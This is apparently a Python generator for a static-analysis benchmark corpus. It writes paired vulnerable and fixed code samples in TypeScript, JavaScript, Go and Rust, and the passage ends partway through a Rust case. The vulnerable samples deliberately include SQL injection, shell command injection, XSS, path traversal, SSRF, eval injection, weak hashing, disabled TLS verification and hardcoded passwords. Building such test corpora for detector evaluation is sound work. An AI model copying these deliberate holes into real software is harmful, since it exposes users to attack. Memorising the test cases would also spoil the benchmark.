#!/usr/bin/env python3
"""Deterministic generator for the `ironoak_polyglot` independent SAST corpus.

Produces 1,460 balanced TP/FP cases (730 vulnerable, 730 safe) across the 15
Ironoak built-in language modes that complement OWASP BenchmarkJava (Java),
OWASP BenchmarkPython (Python), and CASTLE-C250 (C), giving ironoak-sast-bench
substantial, strictly independent coverage across ALL 18 Ironoak languages:

  typescript (160), javascript (120), go (120), rust (120), php_only (120),
  bash (100), hcl (100), cpp (80), csharp (80), php (80), sql (80), html (80),
  json (80), toml (80), asm (60).

Every case is syntactically valid for its target language parser (verified with
Ironoak's assembly parser at 0 syntax errors) and uses idiomatic framework
entry points (Express `app.get`, Go `net/http`, ASP.NET/SqlClient, PDO,
Terraform AWS/GCP, PL/pgSQL, GAS x86_64/AArch64) so Semgrep, CodeQL, Batou,
Gosec, and future SAST engines are evaluated fairly.
"""

from __future__ import annotations

import json
import shutil
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parent.parent
OUT_DIR = ROOT / "corpora" / "ironoak_polyglot"

# 10 distinct realistic domain contexts so cases vary identifiers, routes,
# table/column names, fields, and helper structure rather than cloning one stub.
DOMAINS = [
    {"svc": "orders", "table": "orders", "col": "order_code", "param": "code", "field": "customer_ref", "host": "billing.internal", "bucket": "orders-archive", "role": "orders_reader"},
    {"svc": "users", "table": "accounts", "col": "username", "param": "user", "field": "profile_bio", "host": "identity.internal", "bucket": "user-avatars", "role": "accounts_svc"},
    {"svc": "invoices", "table": "invoices", "col": "invoice_no", "param": "inv", "field": "memo_text", "host": "ledger.internal", "bucket": "invoice-pdfs", "role": "billing_worker"},
    {"svc": "tickets", "table": "support_tickets", "col": "ticket_key", "param": "ticket", "field": "subject_line", "host": "helpdesk.internal", "bucket": "ticket-uploads", "role": "support_agent"},
    {"svc": "shipments", "table": "shipments", "col": "tracking_id", "param": "track", "field": "delivery_note", "host": "logistics.internal", "bucket": "shipping-labels", "role": "dispatch_job"},
    {"svc": "reports", "table": "audit_reports", "col": "report_slug", "param": "slug", "field": "summary_html", "host": "analytics.internal", "bucket": "audit-exports", "role": "report_runner"},
    {"svc": "catalog", "table": "products", "col": "sku_code", "param": "sku", "field": "item_desc", "host": "catalog.internal", "bucket": "product-media", "role": "catalog_sync"},
    {"svc": "sessions", "table": "user_sessions", "col": "session_tag", "param": "sid", "field": "client_label", "host": "auth.internal", "bucket": "session-dumps", "role": "session_gc"},
    {"svc": "webhooks", "table": "webhook_logs", "col": "hook_name", "param": "hook", "field": "payload_note", "host": "events.internal", "bucket": "webhook-dlq", "role": "webhook_relay"},
    {"svc": "devices", "table": "fleet_devices", "col": "serial_no", "param": "serial", "field": "device_alias", "host": "telemetry.internal", "bucket": "firmware-bins", "role": "fleet_updater"},
]


class CorpusBuilder:
    def __init__(self) -> None:
        self.cases: list[dict[str, Any]] = []

    def add(
        self,
        lang: str,
        case_slug: str,
        ext: str,
        code: str,
        vulnerable: bool,
        cwe: str,
        cwe_family: str,
        description: str,
    ) -> None:
        rel_dir = Path("corpora") / "ironoak_polyglot" / lang
        fname = f"{case_slug}.{ext}"
        rel_path = (rel_dir / fname).as_posix()
        full_path = ROOT / rel_path
        full_path.parent.mkdir(parents=True, exist_ok=True)
        full_path.write_text(code.rstrip() + "\n", encoding="utf-8")
        self.cases.append(
            {
                "id": f"ironoak_polyglot/{lang}/{case_slug}",
                "language": lang,
                "tier": "polyglot_independent",
                "expected_vulnerable": vulnerable,
                "cwe": cwe,
                "cwe_family": cwe_family,
                "target_file": rel_path,
                "files": [rel_path],
                "description": description,
            }
        )


# ---------------------------------------------------------------------------
# 1. TypeScript (160 cases: 8 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_typescript(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. SQLi (CWE-89)
        b.add(
            "typescript", f"ts_sqli_{i:02d}_tp", "ts",
            f"""import express, {{ Request, Response }} from "express";
import {{ Pool }} from "pg";

const app = express();
const pool = new Pool();

app.get("/api/{d['svc']}", async (req: Request, res: Response) => {{
  const key = String(req.query.{d['param']} || "");
  const query = "SELECT id, {d['col']} FROM {d['table']} WHERE {d['col']} = '" + key + "'";
  const result = await pool.query(query);
  res.json(result.rows);
}});

export default app;
""",
            True, "CWE-89", "sqli", f"TypeScript Express SQL injection via req.query.{d['param']}",
        )
        b.add(
            "typescript", f"ts_sqli_{i:02d}_fp", "ts",
            f"""import express, {{ Request, Response }} from "express";
import {{ Pool }} from "pg";

const app = express();
const pool = new Pool();

app.get("/api/{d['svc']}", async (req: Request, res: Response) => {{
  const key = String(req.query.{d['param']} || "");
  const result = await pool.query(
    "SELECT id, {d['col']} FROM {d['table']} WHERE {d['col']} = $1",
    [key]
  );
  res.json(result.rows);
}});

export default app;
""",
            False, "CWE-89", "sqli", f"TypeScript Express parameterized query for {d['table']}",
        )

        # 2. CMDi (CWE-78)
        b.add(
            "typescript", f"ts_cmdi_{i:02d}_tp", "ts",
            f"""import express, {{ Request, Response }} from "express";
import {{ exec }} from "child_process";

const app = express();

app.get("/ops/{d['svc']}/diag", (req: Request, res: Response) => {{
  const target = String(req.query.{d['param']} || "");
  exec("dig +short " + target, (err, stdout) => {{
    if (err) {{
      res.status(500).send("error");
      return;
    }}
    res.type("text/plain").send(stdout);
  }});
}});

export default app;
""",
            True, "CWE-78", "cmdi", f"TypeScript Express command injection via child_process.exec ({d['svc']})",
        )
        b.add(
            "typescript", f"ts_cmdi_{i:02d}_fp", "ts",
            f"""import express, {{ Request, Response }} from "express";
import {{ execFile }} from "child_process";

const app = express();

app.get("/ops/{d['svc']}/diag", (req: Request, res: Response) => {{
  const target = String(req.query.{d['param']} || "");
  if (!/^[a-zA-Z0-9.-]{{1,64}}$/.test(target)) {{
    res.status(400).send("invalid");
    return;
  }}
  execFile("/usr/bin/dig", ["+short", target], {{ shell: false }}, (err, stdout) => {{
    if (err) {{
      res.status(500).send("error");
      return;
    }}
    res.type("text/plain").send(stdout);
  }});
}});

export default app;
""",
            False, "CWE-78", "cmdi", f"TypeScript Express safe execFile with allowlist ({d['svc']})",
        )

        # 3. XSS (CWE-79)
        b.add(
            "typescript", f"ts_xss_{i:02d}_tp", "ts",
            f"""import express, {{ Request, Response }} from "express";

const app = express();

app.get("/view/{d['svc']}", (req: Request, res: Response) => {{
  const label = String(req.query.{d['field']} || "");
  res.setHeader("Content-Type", "text/html");
  res.send("<html><body><h1>{d['svc']}</h1><div>" + label + "</div></body></html>");
}});

export default app;
""",
            True, "CWE-79", "xss", f"TypeScript Express reflected XSS in {d['svc']} view",
        )
        b.add(
            "typescript", f"ts_xss_{i:02d}_fp", "ts",
            f"""import express, {{ Request, Response }} from "express";

const app = express();

function escapeHtml(raw: string): string {{
  return raw
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}}

app.get("/view/{d['svc']}", (req: Request, res: Response) => {{
  const label = escapeHtml(String(req.query.{d['field']} || ""));
  res.setHeader("Content-Type", "text/html; charset=utf-8");
  res.send("<html><body><h1>{d['svc']}</h1><div>" + label + "</div></body></html>");
}});

export default app;
""",
            False, "CWE-79", "xss", f"TypeScript Express HTML-escaped output in {d['svc']} view",
        )

        # 4. Path Traversal (CWE-22)
        b.add(
            "typescript", f"ts_pathtrav_{i:02d}_tp", "ts",
            f"""import express, {{ Request, Response }} from "express";
import * as fs from "fs";
import * as path from "path";

const app = express();
const BASE_DIR = "/srv/{d['svc']}/files";

app.get("/files/{d['svc']}", (req: Request, res: Response) => {{
  const name = String(req.query.{d['param']} || "");
  const fullPath = path.join(BASE_DIR, name);
  const content = fs.readFileSync(fullPath, "utf8");
  res.send(content);
}});

export default app;
""",
            True, "CWE-22", "pathtraver", f"TypeScript Express path traversal reading {d['svc']} file",
        )
        b.add(
            "typescript", f"ts_pathtrav_{i:02d}_fp", "ts",
            f"""import express, {{ Request, Response }} from "express";
import * as fs from "fs";
import * as path from "path";

const app = express();
const BASE_DIR = path.resolve("/srv/{d['svc']}/files");

app.get("/files/{d['svc']}", (req: Request, res: Response) => {{
  const name = path.basename(String(req.query.{d['param']} || ""));
  const resolved = path.resolve(BASE_DIR, name);
  if (!resolved.startsWith(BASE_DIR + path.sep)) {{
    res.status(403).send("forbidden");
    return;
  }}
  const content = fs.readFileSync(resolved, "utf8");
  res.send(content);
}});

export default app;
""",
            False, "CWE-22", "pathtraver", f"TypeScript Express basename + prefix containment for {d['svc']}",
        )

        # 5. SSRF (CWE-918)
        b.add(
            "typescript", f"ts_ssrf_{i:02d}_tp", "ts",
            f"""import express, {{ Request, Response }} from "express";

const app = express();

app.get("/proxy/{d['svc']}", async (req: Request, res: Response) => {{
  const upstream = String(req.query.{d['param']} || "");
  const resp = await fetch(upstream);
  const body = await resp.text();
  res.send(body);
}});

export default app;
""",
            True, "CWE-918", "ssrf", f"TypeScript Express SSRF via user-controlled fetch URL ({d['svc']})",
        )
        b.add(
            "typescript", f"ts_ssrf_{i:02d}_fp", "ts",
            f"""import express, {{ Request, Response }} from "express";

const app = express();
const ALLOWED: Record<string, string> = {{
  primary: "https://{d['host']}/v1/{d['svc']}",
  fallback: "https://{d['host']}/v2/{d['svc']}",
}};

app.get("/proxy/{d['svc']}", async (req: Request, res: Response) => {{
  const key = String(req.query.{d['param']} || "primary");
  const target = ALLOWED[key] || ALLOWED.primary;
  const resp = await fetch(target);
  const body = await resp.text();
  res.send(body);
}});

export default app;
""",
            False, "CWE-918", "ssrf", f"TypeScript Express allowlisted upstream URL fetch ({d['svc']})",
        )

        # 6. Open Redirect (CWE-601)
        b.add(
            "typescript", f"ts_redirect_{i:02d}_tp", "ts",
            f"""import express, {{ Request, Response }} from "express";

const app = express();

app.get("/go/{d['svc']}", (req: Request, res: Response) => {{
  const nextUrl = String(req.query.{d['param']} || "/");
  res.redirect(nextUrl);
}});

export default app;
""",
            True, "CWE-601", "redirect", f"TypeScript Express open redirect via req.query.{d['param']}",
        )
        b.add(
            "typescript", f"ts_redirect_{i:02d}_fp", "ts",
            f"""import express, {{ Request, Response }} from "express";

const app = express();
const ROUTES: Record<string, string> = {{
  home: "/{d['svc']}",
  list: "/{d['svc']}/all",
}};

app.get("/go/{d['svc']}", (req: Request, res: Response) => {{
  const key = String(req.query.{d['param']} || "home");
  res.redirect(ROUTES[key] || "/{d['svc']}");
}});

export default app;
""",
            False, "CWE-601", "redirect", f"TypeScript Express fixed route redirect map ({d['svc']})",
        )

        # 7. Weak Hash / Crypto (CWE-328)
        b.add(
            "typescript", f"ts_hash_{i:02d}_tp", "ts",
            f"""import * as crypto from "crypto";

export function digestToken_{d['svc']}(secretInput: string): string {{
  return crypto.createHash("md5").update(secretInput).digest("hex");
}}
""",
            True, "CWE-328", "hash", f"TypeScript weak MD5 hash in {d['svc']}",
        )
        b.add(
            "typescript", f"ts_hash_{i:02d}_fp", "ts",
            f"""import * as crypto from "crypto";

export function digestToken_{d['svc']}(secretInput: string, salt: Buffer): string {{
  return crypto.scryptSync(secretInput, salt, 32).toString("hex");
}}
""",
            False, "CWE-328", "hash", f"TypeScript strong scrypt key derivation in {d['svc']}",
        )

        # 8. Code Injection / eval (CWE-94)
        b.add(
            "typescript", f"ts_codei_{i:02d}_tp", "ts",
            f"""import express, {{ Request, Response }} from "express";

const app = express();

app.get("/calc/{d['svc']}", (req: Request, res: Response) => {{
  const expr = String(req.query.{d['param']} || "0");
  const out = eval("(" + expr + ")");
  res.json({{ value: out }});
}});

export default app;
""",
            True, "CWE-94", "codei", f"TypeScript Express code injection via eval ({d['svc']})",
        )
        b.add(
            "typescript", f"ts_codei_{i:02d}_fp", "ts",
            f"""import express, {{ Request, Response }} from "express";

const app = express();

app.get("/calc/{d['svc']}", (req: Request, res: Response) => {{
  const raw = String(req.query.{d['param']} || "0");
  const num = Number.parseInt(raw, 10);
  if (!Number.isFinite(num)) {{
    res.status(400).json({{ error: "bad_number" }});
    return;
  }}
  res.json({{ value: num * 2 }});
}});

export default app;
""",
            False, "CWE-94", "codei", f"TypeScript Express safe integer parsing without eval ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 2. JavaScript (120 cases: 6 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_javascript(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. SQLi
        b.add(
            "javascript", f"js_sqli_{i:02d}_tp", "js",
            f"""const express = require("express");
const {{ Pool }} = require("pg");

const app = express();
const db = new Pool();

app.get("/v1/{d['svc']}", async (req, res) => {{
  const val = req.query.{d['param']};
  const sql = `SELECT * FROM {d['table']} WHERE {d['col']} = '${{val}}'`;
  const rows = await db.query(sql);
  res.json(rows.rows);
}});

module.exports = app;
""",
            True, "CWE-89", "sqli", f"JavaScript Express SQL injection via template literal ({d['svc']})",
        )
        b.add(
            "javascript", f"js_sqli_{i:02d}_fp", "js",
            f"""const express = require("express");
const {{ Pool }} = require("pg");

const app = express();
const db = new Pool();

app.get("/v1/{d['svc']}", async (req, res) => {{
  const val = String(req.query.{d['param']} || "");
  const rows = await db.query("SELECT * FROM {d['table']} WHERE {d['col']} = $1", [val]);
  res.json(rows.rows);
}});

module.exports = app;
""",
            False, "CWE-89", "sqli", f"JavaScript Express parameterized SQL query ({d['svc']})",
        )

        # 2. CMDi
        b.add(
            "javascript", f"js_cmdi_{i:02d}_tp", "js",
            f"""const express = require("express");
const {{ execSync }} = require("child_process");

const app = express();

app.get("/v1/{d['svc']}/ping", (req, res) => {{
  const host = req.query.{d['param']};
  const out = execSync("ping -c 1 " + host);
  res.send(out.toString());
}});

module.exports = app;
""",
            True, "CWE-78", "cmdi", f"JavaScript Express command injection via execSync ({d['svc']})",
        )
        b.add(
            "javascript", f"js_cmdi_{i:02d}_fp", "js",
            f"""const express = require("express");
const {{ execFileSync }} = require("child_process");

const app = express();

app.get("/v1/{d['svc']}/ping", (req, res) => {{
  const host = String(req.query.{d['param']} || "");
  if (!/^[a-zA-Z0-9.-]+$/.test(host)) {{
    return res.status(400).send("invalid");
  }}
  const out = execFileSync("/sbin/ping", ["-c", "1", host], {{ shell: false }});
  res.send(out.toString());
}});

module.exports = app;
""",
            False, "CWE-78", "cmdi", f"JavaScript Express safe execFileSync ({d['svc']})",
        )

        # 3. XSS
        b.add(
            "javascript", f"js_xss_{i:02d}_tp", "js",
            f"""const express = require("express");

const app = express();

app.get("/v1/{d['svc']}/preview", (req, res) => {{
  const text = req.query.{d['field']};
  res.send("<div class='{d['svc']}'>" + text + "</div>");
}});

module.exports = app;
""",
            True, "CWE-79", "xss", f"JavaScript Express reflected XSS ({d['svc']})",
        )
        b.add(
            "javascript", f"js_xss_{i:02d}_fp", "js",
            f"""const express = require("express");

const app = express();

app.get("/v1/{d['svc']}/preview", (req, res) => {{
  const text = String(req.query.{d['field']} || "");
  res.json({{ service: "{d['svc']}", preview: text }});
}});

module.exports = app;
""",
            False, "CWE-79", "xss", f"JavaScript Express safe JSON response ({d['svc']})",
        )

        # 4. Path Traversal
        b.add(
            "javascript", f"js_pathtrav_{i:02d}_tp", "js",
            f"""const express = require("express");
const fs = require("fs");
const path = require("path");

const app = express();

app.get("/v1/{d['svc']}/download", (req, res) => {{
  const f = req.query.{d['param']};
  const target = path.join("/var/data/{d['svc']}", f);
  res.send(fs.readFileSync(target, "utf8"));
}});

module.exports = app;
""",
            True, "CWE-22", "pathtraver", f"JavaScript Express path traversal ({d['svc']})",
        )
        b.add(
            "javascript", f"js_pathtrav_{i:02d}_fp", "js",
            f"""const express = require("express");
const fs = require("fs");
const path = require("path");

const app = express();
const ROOT_DIR = path.resolve("/var/data/{d['svc']}");

app.get("/v1/{d['svc']}/download", (req, res) => {{
  const safe = path.basename(String(req.query.{d['param']} || ""));
  const target = path.resolve(ROOT_DIR, safe);
  if (!target.startsWith(ROOT_DIR + path.sep)) {{
    return res.status(403).end();
  }}
  res.send(fs.readFileSync(target, "utf8"));
}});

module.exports = app;
""",
            False, "CWE-22", "pathtraver", f"JavaScript Express confined path read ({d['svc']})",
        )

        # 5. Prototype Pollution / eval
        b.add(
            "javascript", f"js_codei_{i:02d}_tp", "js",
            f"""const express = require("express");

const app = express();

app.get("/v1/{d['svc']}/eval", (req, res) => {{
  const fn = new Function("x", "return " + req.query.{d['param']});
  res.json({{ result: fn(1) }});
}});

module.exports = app;
""",
            True, "CWE-94", "codei", f"JavaScript Express new Function code injection ({d['svc']})",
        )
        b.add(
            "javascript", f"js_codei_{i:02d}_fp", "js",
            f"""const express = require("express");

const app = express();
const OPS = {{ double: (x) => x * 2, inc: (x) => x + 1 }};

app.get("/v1/{d['svc']}/eval", (req, res) => {{
  const op = OPS[String(req.query.{d['param']} || "inc")] || OPS.inc;
  res.json({{ result: op(1) }});
}});

module.exports = app;
""",
            False, "CWE-94", "codei", f"JavaScript Express safe operation dispatch table ({d['svc']})",
        )

        # 6. Weak Crypto (SHA1)
        b.add(
            "javascript", f"js_hash_{i:02d}_tp", "js",
            f"""const crypto = require("crypto");

function hash_{d['svc']}(value) {{
  return crypto.createHash("sha1").update(value).digest("hex");
}}

module.exports = {{ hash_{d['svc']} }};
""",
            True, "CWE-328", "hash", f"JavaScript weak SHA-1 hash ({d['svc']})",
        )
        b.add(
            "javascript", f"js_hash_{i:02d}_fp", "js",
            f"""const crypto = require("crypto");

function hash_{d['svc']}(value) {{
  return crypto.createHash("sha256").update(value).digest("hex");
}}

module.exports = {{ hash_{d['svc']} }};
""",
            False, "CWE-328", "hash", f"JavaScript strong SHA-256 hash ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 3. Go (120 cases: 6 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_go(b: CorpusBuilder) -> None:
    go_mod = OUT_DIR / "go" / "go.mod"
    go_mod.parent.mkdir(parents=True, exist_ok=True)
    go_mod.write_text("module ironoak.sec/polyglot\n\ngo 1.21\n", encoding="utf-8")
    for i, d in enumerate(DOMAINS, 1):
        # 1. SQLi
        b.add(
            "go", f"go_sqli_{i:02d}_tp", "go",
            f"""package polyglot

import (
\t"database/sql"
\t"fmt"
\t"net/http"
)

func HandleLookup{i}(db *sql.DB, w http.ResponseWriter, r *http.Request) {{
\tkey := r.URL.Query().Get("{d['param']}")
\tq := fmt.Sprintf("SELECT id FROM {d['table']} WHERE {d['col']} = '%s'", key)
\trows, err := db.Query(q)
\tif err != nil {{
\t\thttp.Error(w, "db error", http.StatusInternalServerError)
\t\treturn
\t}}
\tdefer rows.Close()
\tw.WriteHeader(http.StatusOK)
}}
""",
            True, "CWE-89", "sqli", f"Go net/http SQL injection via fmt.Sprintf ({d['svc']})",
        )
        b.add(
            "go", f"go_sqli_{i:02d}_fp", "go",
            f"""package polyglot

import (
\t"database/sql"
\t"net/http"
)

func HandleLookupSafe{i}(db *sql.DB, w http.ResponseWriter, r *http.Request) {{
\tkey := r.URL.Query().Get("{d['param']}")
\trows, err := db.Query("SELECT id FROM {d['table']} WHERE {d['col']} = $1", key)
\tif err != nil {{
\t\thttp.Error(w, "db error", http.StatusInternalServerError)
\t\treturn
\t}}
\tdefer rows.Close()
\tw.WriteHeader(http.StatusOK)
}}
""",
            False, "CWE-89", "sqli", f"Go net/http parameterized SQL query ({d['svc']})",
        )

        # 2. CMDi
        b.add(
            "go", f"go_cmdi_{i:02d}_tp", "go",
            f"""package polyglot

import (
\t"net/http"
\t"os/exec"
)

func HandleDiag{i}(w http.ResponseWriter, r *http.Request) {{
\tinput := r.URL.Query().Get("{d['param']}")
\tout, err := exec.Command("sh", "-c", "host " + input).CombinedOutput()
\tif err != nil {{
\t\thttp.Error(w, "failed", http.StatusInternalServerError)
\t\treturn
\t}}
\t_, _ = w.Write(out)
}}
""",
            True, "CWE-78", "cmdi", f"Go net/http shell command injection ({d['svc']})",
        )
        b.add(
            "go", f"go_cmdi_{i:02d}_fp", "go",
            f"""package polyglot

import (
\t"net/http"
\t"os/exec"
)

func HandleDiagSafe{i}(w http.ResponseWriter, r *http.Request) {{
\tallowed := map[string]string{{"primary": "{d['host']}", "backup": "backup.{d['host']}"}}
\ttarget, ok := allowed[r.URL.Query().Get("{d['param']}")]
\tif !ok {{
\t\thttp.Error(w, "bad target", http.StatusBadRequest)
\t\treturn
\t}}
\tout, err := exec.Command("/usr/bin/host", target).CombinedOutput()
\tif err != nil {{
\t\thttp.Error(w, "failed", http.StatusInternalServerError)
\t\treturn
\t}}
\t_, _ = w.Write(out)
}}
""",
            False, "CWE-78", "cmdi", f"Go net/http allowlisted exec.Command ({d['svc']})",
        )

        # 3. Path Traversal
        b.add(
            "go", f"go_pathtrav_{i:02d}_tp", "go",
            f"""package polyglot

import (
\t"net/http"
\t"os"
\t"path/filepath"
)

func HandleRead{i}(w http.ResponseWriter, r *http.Request) {{
\tname := r.URL.Query().Get("{d['param']}")
\tdata, err := os.ReadFile(filepath.Join("/srv/{d['svc']}", name))
\tif err != nil {{
\t\thttp.Error(w, "not found", http.StatusNotFound)
\t\treturn
\t}}
\t_, _ = w.Write(data)
}}
""",
            True, "CWE-22", "pathtraver", f"Go net/http path traversal in os.ReadFile ({d['svc']})",
        )
        b.add(
            "go", f"go_pathtrav_{i:02d}_fp", "go",
            f"""package polyglot

import (
\t"net/http"
\t"os"
\t"path/filepath"
\t"strings"
)

func HandleReadSafe{i}(w http.ResponseWriter, r *http.Request) {{
\tbase := "/srv/{d['svc']}"
\tclean := filepath.Base(r.URL.Query().Get("{d['param']}"))
\tfull := filepath.Join(base, clean)
\tif !strings.HasPrefix(full, base+string(filepath.Separator)) {{
\t\thttp.Error(w, "forbidden", http.StatusForbidden)
\t\treturn
\t}}
\tdata, err := os.ReadFile(full)
\tif err != nil {{
\t\thttp.Error(w, "not found", http.StatusNotFound)
\t\treturn
\t}}
\t_, _ = w.Write(data)
}}
""",
            False, "CWE-22", "pathtraver", f"Go net/http safe basename + prefix check ({d['svc']})",
        )

        # 4. SSRF
        b.add(
            "go", f"go_ssrf_{i:02d}_tp", "go",
            f"""package polyglot

import (
\t"io"
\t"net/http"
)

func HandleFetch{i}(w http.ResponseWriter, r *http.Request) {{
\turl := r.URL.Query().Get("{d['param']}")
\tresp, err := http.Get(url)
\tif err != nil {{
\t\thttp.Error(w, "upstream error", http.StatusBadGateway)
\t\treturn
\t}}
\tdefer resp.Body.Close()
\t_, _ = io.Copy(w, resp.Body)
}}
""",
            True, "CWE-918", "ssrf", f"Go net/http SSRF via untrusted http.Get ({d['svc']})",
        )
        b.add(
            "go", f"go_ssrf_{i:02d}_fp", "go",
            f"""package polyglot

import (
\t"io"
\t"net/http"
)

func HandleFetchSafe{i}(w http.ResponseWriter, r *http.Request) {{
\tresp, err := http.Get("https://{d['host']}/health")
\tif err != nil {{
\t\thttp.Error(w, "upstream error", http.StatusBadGateway)
\t\treturn
\t}}
\tdefer resp.Body.Close()
\t_, _ = io.Copy(w, resp.Body)
}}
""",
            False, "CWE-918", "ssrf", f"Go net/http constant internal URL fetch ({d['svc']})",
        )

        # 5. Weak Hash (MD5)
        b.add(
            "go", f"go_hash_{i:02d}_tp", "go",
            f"""package polyglot

import (
\t"crypto/md5"
\t"encoding/hex"
)

func Digest{i}(secret string) string {{
\tsum := md5.Sum([]byte(secret))
\treturn hex.EncodeToString(sum[:])
}}
""",
            True, "CWE-328", "hash", f"Go weak crypto/md5 digest ({d['svc']})",
        )
        b.add(
            "go", f"go_hash_{i:02d}_fp", "go",
            f"""package polyglot

import (
\t"crypto/sha256"
\t"encoding/hex"
)

func DigestSafe{i}(secret string) string {{
\tsum := sha256.Sum256([]byte(secret))
\treturn hex.EncodeToString(sum[:])
}}
""",
            False, "CWE-328", "hash", f"Go strong crypto/sha256 digest ({d['svc']})",
        )

        # 6. TLS InsecureSkipVerify (CWE-295)
        b.add(
            "go", f"go_tls_{i:02d}_tp", "go",
            f"""package polyglot

import (
\t"crypto/tls"
\t"net/http"
)

func NewClient{i}() *http.Client {{
\ttr := &http.Transport{{
\t\tTLSClientConfig: &tls.Config{{InsecureSkipVerify: true}},
\t}}
\treturn &http.Client{{Transport: tr}}
}}
""",
            True, "CWE-295", "crypto", f"Go tls.Config InsecureSkipVerify enabled ({d['svc']})",
        )
        b.add(
            "go", f"go_tls_{i:02d}_fp", "go",
            f"""package polyglot

import (
\t"crypto/tls"
\t"net/http"
)

func NewClientSafe{i}() *http.Client {{
\ttr := &http.Transport{{
\t\tTLSClientConfig: &tls.Config{{MinVersion: tls.VersionTLS13}},
\t}}
\treturn &http.Client{{Transport: tr}}
}}
""",
            False, "CWE-295", "crypto", f"Go tls.Config enforcing TLS 1.3 ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 4. Rust (120 cases: 6 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_rust(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. CMDi
        b.add(
            "rust", f"rs_cmdi_{i:02d}_tp", "rs",
            f"""use std::process::Command;

pub fn inspect_{d['svc']}(user_arg: &str) -> std::io::Result<String> {{
    let cmd = format!("ls -la /srv/{d['svc']}/{{}}", user_arg);
    let out = Command::new("sh").arg("-c").arg(cmd).output()?;
    Ok(String::from_utf8_lossy(&out.stdout).into_owned())
}}
""",
            True, "CWE-78", "cmdi", f"Rust sh -c command injection ({d['svc']})",
        )
        b.add(
            "rust", f"rs_cmdi_{i:02d}_fp", "rs",
            f"""use std::process::Command;

pub fn inspect_{d['svc']}_safe(user_arg: &str) -> std::io::Result<String> {{
    if !user_arg.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {{
        return Err(std::io::Error::new(std::io::ErrorKind::InvalidInput, "invalid"));
    }}
    let path = format!("/srv/{d['svc']}/{{}}", user_arg);
    let out = Command::new("/bin/ls").arg("-la").arg(path).output()?;
    Ok(String::from_utf8_lossy(&out.stdout).into_owned())
}}
""",
            False, "CWE-78", "cmdi", f"Rust direct argv Command::new without shell ({d['svc']})",
        )

        # 2. SQLi
        b.add(
            "rust", f"rs_sqli_{i:02d}_tp", "rs",
            f"""pub trait DbConn {{
    fn execute_raw(&self, sql: &str) -> Result<usize, String>;
}}

pub fn find_{d['svc']}(conn: &dyn DbConn, key: &str) -> Result<usize, String> {{
    let query = format!("SELECT * FROM {d['table']} WHERE {d['col']} = '{{}}'", key);
    conn.execute_raw(&query)
}}
""",
            True, "CWE-89", "sqli", f"Rust SQL query constructed via format! ({d['svc']})",
        )
        b.add(
            "rust", f"rs_sqli_{i:02d}_fp", "rs",
            f"""pub trait DbConn {{
    fn execute_bound(&self, sql: &str, params: &[&str]) -> Result<usize, String>;
}}

pub fn find_{d['svc']}_safe(conn: &dyn DbConn, key: &str) -> Result<usize, String> {{
    conn.execute_bound("SELECT * FROM {d['table']} WHERE {d['col']} = $1", &[key])
}}
""",
            False, "CWE-89", "sqli", f"Rust parameterized SQL query ({d['svc']})",
        )

        # 3. Path Traversal
        b.add(
            "rust", f"rs_pathtrav_{i:02d}_tp", "rs",
            f"""use std::fs;
use std::path::PathBuf;

pub fn load_{d['svc']}_doc(user_file: &str) -> std::io::Result<String> {{
    let mut p = PathBuf::from("/srv/{d['svc']}");
    p.push(user_file);
    fs::read_to_string(p)
}}
""",
            True, "CWE-22", "pathtraver", f"Rust PathBuf::push path traversal ({d['svc']})",
        )
        b.add(
            "rust", f"rs_pathtrav_{i:02d}_fp", "rs",
            f"""use std::fs;
use std::path::{{Component, Path, PathBuf}};

pub fn load_{d['svc']}_doc_safe(user_file: &str) -> std::io::Result<String> {{
    let rel = Path::new(user_file);
    if rel.components().any(|c| !matches!(c, Component::Normal(_))) {{
        return Err(std::io::Error::new(std::io::ErrorKind::PermissionDenied, "traversal"));
    }}
    let base = PathBuf::from("/srv/{d['svc']}").canonicalize()?;
    let target = base.join(rel).canonicalize()?;
    if !target.starts_with(&base) {{
        return Err(std::io::Error::new(std::io::ErrorKind::PermissionDenied, "escape"));
    }}
    fs::read_to_string(target)
}}
""",
            False, "CWE-22", "pathtraver", f"Rust canonicalize + starts_with path guard ({d['svc']})",
        )

        # 4. Unsafe Memory / Raw Pointer Deref (CWE-787)
        b.add(
            "rust", f"rs_mem_{i:02d}_tp", "rs",
            f"""pub fn write_{d['svc']}_unchecked(buf: &mut [u8], idx: usize, val: u8) {{
    unsafe {{
        *buf.as_mut_ptr().add(idx) = val;
    }}
}}
""",
            True, "CWE-787", "memory", f"Rust unchecked raw pointer write OOB ({d['svc']})",
        )
        b.add(
            "rust", f"rs_mem_{i:02d}_fp", "rs",
            f"""pub fn write_{d['svc']}_checked(buf: &mut [u8], idx: usize, val: u8) -> bool {{
    if let Some(slot) = buf.get_mut(idx) {{
        *slot = val;
        true
    }} else {{
        false
    }}
}}
""",
            False, "CWE-787", "memory", f"Rust bounds-checked slice get_mut ({d['svc']})",
        )

        # 5. Hardcoded Secrets (CWE-798)
        b.add(
            "rust", f"rs_secret_{i:02d}_tp", "rs",
            f"""pub fn {d['svc']}_api_headers() -> (&'static str, &'static str) {{
    let api_password = "HardcodedProdSecret_{d['svc']}_{i:02d}998877!";
    ("Authorization", api_password)
}}
""",
            True, "CWE-798", "secrets", f"Rust hardcoded API password ({d['svc']})",
        )
        b.add(
            "rust", f"rs_secret_{i:02d}_fp", "rs",
            f"""pub fn {d['svc']}_api_headers() -> Result<(String, String), std::env::VarError> {{
    let api_key = std::env::var("{d['svc'].upper()}_API_KEY")?;
    Ok(("Authorization".to_string(), api_key))
}}
""",
            False, "CWE-798", "secrets", f"Rust API key loaded from environment ({d['svc']})",
        )

        # 6. Weak Crypto / Transmute / Unwrap-like insecure TLS config
        b.add(
            "rust", f"rs_tls_{i:02d}_tp", "rs",
